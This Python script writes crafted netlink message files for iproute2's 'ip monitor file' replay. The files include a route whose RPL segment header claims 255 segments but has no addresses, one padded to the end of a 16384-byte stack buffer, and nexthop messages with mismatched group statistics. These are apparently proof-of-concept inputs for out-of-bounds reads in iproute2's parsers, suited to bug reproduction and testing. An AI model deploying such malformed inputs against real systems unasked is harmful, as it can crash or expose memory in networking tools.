#!/usr/bin/env python3
"""Write crafted netlink messages for `ip monitor file`, which replays a
file of raw nlmsghdr-framed messages (lib/libnetlink.c rtnl_from_file).

  rpl.bin       RTM_NEWROUTE whose RPL_IPTUNNEL_SRH is the 8-byte header
                alone, with segments_left 255.
  rpl-end.bin   The same, padded so the SRH sits at the end of
                rtnl_from_file's 16384-byte stack buffer.
  nhstats.bin   RTM_NEWNEXTHOP with a one-member NHA_GROUP and an
                NHA_GROUP_STATS of 8 entries.
  nhstats0.bin  RTM_NEWNEXTHOP with NHA_GROUP_STATS and no NHA_GROUP.
"""
import os
import struct
import sys

NLA_F_NESTED = 0x8000
RTM_NEWROUTE, RTM_NEWNEXTHOP = 24, 104
RTA_DST, RTA_OIF, RTA_ENCAP_TYPE, RTA_ENCAP = 1, 4, 21, 22
LWTUNNEL_ENCAP_RPL, RPL_IPTUNNEL_SRH = 8, 1
NHA_ID, NHA_GROUP, NHA_GROUP_STATS = 1, 2, 15
NHA_GROUP_STATS_ENTRY, ENTRY_ID, ENTRY_PACKETS = 1, 1, 2
BUF = 16384  # rtnl_from_file's buffer


def attr(typ, val):
    a = struct.pack("<HH", 4 + len(val), typ) + val
    return a + b"\0" * (-len(a) % 4)


def msg(typ, hdr, attrs):
    body = hdr + attrs
    return struct.pack("<IHHII", 16 + len(body), typ, 0, 0, 0) + body


def rpl_route(pad=0):
    rtm = struct.pack("<BBBBBBBBI", 10, 64, 0, 0, 254, 3, 0, 1, 0)
    srh = struct.pack("<BBBBI", 0, 0, 3, 255, 0)  # no addresses at all
    attrs = attr(RTA_DST, bytes.fromhex("20010db8000200000000000000000000"))
    attrs += attr(RTA_OIF, struct.pack("<I", 1))
    if pad:
        # An attribute type print_route ignores, sized to push the SRH to
        # the end of the buffer.
        attrs += attr(0x7ff0, b"\x41" * pad)
    attrs += attr(RTA_ENCAP_TYPE, struct.pack("<H", LWTUNNEL_ENCAP_RPL))
    # print_route parses top-level attrs with flags=0, so RTA_ENCAP must
    # not carry NLA_F_NESTED or it would not match.
    attrs += attr(RTA_ENCAP, attr(RPL_IPTUNNEL_SRH, srh))
    return msg(RTM_NEWROUTE, rtm, attrs)


def nh(group_members, entries):
    nhm = struct.pack("<BBBBI", 0, 0, 3, 0, 0)
    attrs = attr(NHA_ID, struct.pack("<I", 10))
    if group_members:
        attrs += attr(NHA_GROUP, b"".join(struct.pack("<IBBH", i, 0, 0, 0) for i in range(1, group_members + 1)))
    stats = b"".join(
        attr(NHA_GROUP_STATS_ENTRY | NLA_F_NESTED,
             attr(ENTRY_ID, struct.pack("<I", 100 + i)) + attr(ENTRY_PACKETS, struct.pack("<Q", 0x4141414141414141)))
        for i in range(entries))
    attrs += attr(NHA_GROUP_STATS | NLA_F_NESTED, stats)
    return msg(RTM_NEWNEXTHOP, nhm, attrs)


def main(out):
    os.makedirs(out, exist_ok=True)
    base = len(rpl_route())
    files = {
        "rpl.bin": rpl_route(),
        "rpl-end.bin": rpl_route(pad=BUF - base - 8),
        "nhstats.bin": nh(1, 8),
        "nhstats0.bin": nh(0, 8),
    }
    for name, m in files.items():
        assert len(m) <= BUF, (name, len(m))
        with open(f"{out}/{name}", "wb") as f:
            f.write(m)
        print(name, len(m))


if __name__ == "__main__":
    main(sys.argv[1])
